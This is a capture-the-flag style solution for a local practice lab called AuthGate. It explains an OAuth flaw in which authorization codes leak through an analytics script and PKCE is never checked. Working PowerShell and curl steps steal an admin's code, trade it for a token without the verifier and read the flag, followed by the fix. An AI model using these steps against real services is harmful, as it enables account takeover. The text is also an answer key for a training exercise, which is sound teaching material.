# AuthGate — Solution

> Locked until every bug is found (or you give up). Unlock with
> `bountylab solution authgate`.

Start with `bountylab start authgate` and open `http://127.0.0.1:18101`.

---

## 1. `pkce-downgrade` (critical, CWE-287, 600 points)

**Root causes:**
1. `/callback` embeds the authorization code in third-party URLs
   (`/ads/track.js?ref=<code>`), and those requests are logged.
2. `/oauth/token` stores the `code_challenge` but never compares it with
   `code_verifier`, so a stolen code can be exchanged by anyone.

1. Make the admin open an authorize URL (the bot has the admin session):

```powershell
$url = "http://127.0.0.1:18101/oauth/authorize?response_type=code&redirect_uri=http%3A%2F%2F127.0.0.1%3A18101%2Fcallback&code_challenge=abc123"
@{ url = $url } | ConvertTo-Json -Compress | Set-Content -Encoding ascii r.json
curl.exe -s -X POST http://127.0.0.1:18101/api/report -H "Content-Type: application/json" --data-binary "@r.json"
```

2. The callback page loads the analytics script with the code; read the leak:

```powershell
$code = ((curl.exe -s http://127.0.0.1:18101/api/leaked | ConvertFrom-Json).codes | Where-Object { $_ })[-1]
$code
```

3. Exchange the code **without** the verifier (PKCE is not enforced):

```powershell
$token = (curl.exe -s -X POST http://127.0.0.1:18101/oauth/token -d "code=$code" | ConvertFrom-Json).access_token
curl.exe -s http://127.0.0.1:18101/api/admin/flag -H "Authorization: Bearer $token"
```

```
FLAG(pkc3_d0wngr4d3_c0d3_w1th0ut_v3r1f13r)
```

**Fix:** verify `BASE64URL(SHA256(code_verifier)) === code_challenge` before
issuing tokens, never put codes in URLs loaded by third parties, and bind
codes to the client + redirect URI.
